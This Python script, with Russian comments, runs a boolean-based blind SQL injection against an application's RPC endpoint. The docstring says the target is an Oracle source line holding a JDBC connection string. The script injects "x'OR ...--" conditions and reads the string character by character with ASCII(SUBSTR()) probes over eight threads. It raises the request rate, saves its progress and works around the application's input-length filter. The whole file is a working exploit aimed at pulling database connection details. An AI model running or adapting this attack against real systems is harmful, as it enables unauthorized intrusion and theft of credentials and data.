"""Чтение строки исходника ALL_SOURCE со строкой подключения JDBC.

Строка с 'jdbc' в схеме экземпляра (не SYS) единственная, но её полный
адрес не помещается в лимит поля вместе с ASCII(SUBSTR(...)): фильтр
приложения обрезает условие на 91 символе. Поэтому в фильтре оставлен
короткий маркер 'jdb', а строка выбирается по LINE.

    python3 jdbc_read.py read 1 70
"""
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import inventory  # noqa: E402
from rpc import build_frame, session_request  # noqa: E402

inventory.GATE.rate = 300.0

PREFIX = "x'OR "
SUFFIX = "--"
WORKERS = 8
STATE = '/vercel/share/v0-project/data/grp/jdbc_read.json'
MARK = 'jdb'

COMMON = (
    [32] + list(range(65, 91)) + list(range(48, 58)) +
    [95, 40, 41, 44, 46, 39, 58, 61, 45, 43, 42, 59, 33, 47, 10, 9] +
    list(range(97, 123))
)


def truth(cond, attempts=2, timeout=60):
    value = PREFIX + cond + SUFFIX
    if len(value) > 100:
        raise ValueError('не помещается (%d B)' % len(value))
    last = None
    for _ in range(attempts):
        try:
            frame = build_frame('Тест Тест Тест', value)
            st, data, _ = session_request(frame, timeout=timeout)
            if st != 200:
                last = 'статус %s' % st
                continue
            return b'//OK[' in data
        except Exception as exc:  # noqa: BLE001
            last = exc
    raise RuntimeError('проба не выполнена (%s)' % last)


def load():
    if os.path.exists(STATE):
        try:
            with open(STATE, encoding='utf-8') as fh:
                return json.load(fh)
        except ValueError:
            pass
    return {}


def save(state):
    tmp = STATE + '.tmp'
    with open(tmp, 'w', encoding='utf-8') as fh:
        json.dump(state, fh, ensure_ascii=False, indent=1)
    os.replace(tmp, STATE)


def count_unique():
    cond = ("(SELECT COUNT(*) FROM ALL_SOURCE WHERE LINE=1 AND "
            "INSTR(TEXT,'%s')!=0)=1" % MARK)
    return truth(cond)


def read(start, stop):
    state = load()
    inner = ("(SELECT TEXT FROM ALL_SOURCE WHERE LINE=1 AND "
             "INSTR(TEXT,'%s')!=0)" % MARK)
    chars = {int(k): v for k, v in state.get('chars', {}).items()}
    order = COMMON + [c for c in range(32, 127) if c not in COMMON]

    def probe(pos, code):
        cond = 'ASCII(SUBSTR(%s,%d))=%d' % (inner, pos, code)
        if len(PREFIX + cond + SUFFIX) > 100:
            return None
        inventory.GATE.wait()
        try:
            return code if truth(cond) else None
        except Exception:  # noqa: BLE001
            return None

    def read_position(pos):
        for code in order:
            res = probe(pos, code)
            if res is not None:
                return pos, res
        return pos, None

    with ThreadPoolExecutor(max_workers=WORKERS) as pool:
        pending = [p for p in range(start, stop + 1) if p not in chars]
        while pending:
            step = pending[:WORKERS * 2]
            pending = pending[len(step):]
            for pos, res in pool.map(read_position, step):
                if res is not None:
                    chars[pos] = res
            state['chars'] = {str(k): v for k, v in chars.items()}
            save(state)
            text = ''.join(chr(chars[p]) for p in sorted(chars))
            print(repr(text), flush=True)
    text = ''.join(chr(chars[p]) for p in sorted(chars))
    state['text'] = text
    save(state)
    print(repr(text))


if __name__ == '__main__':
    if sys.argv[1] == 'check':
        print('уникальность строки (LINE=1, jdb):', count_unique())
    else:
        read(int(sys.argv[2]), int(sys.argv[3]))
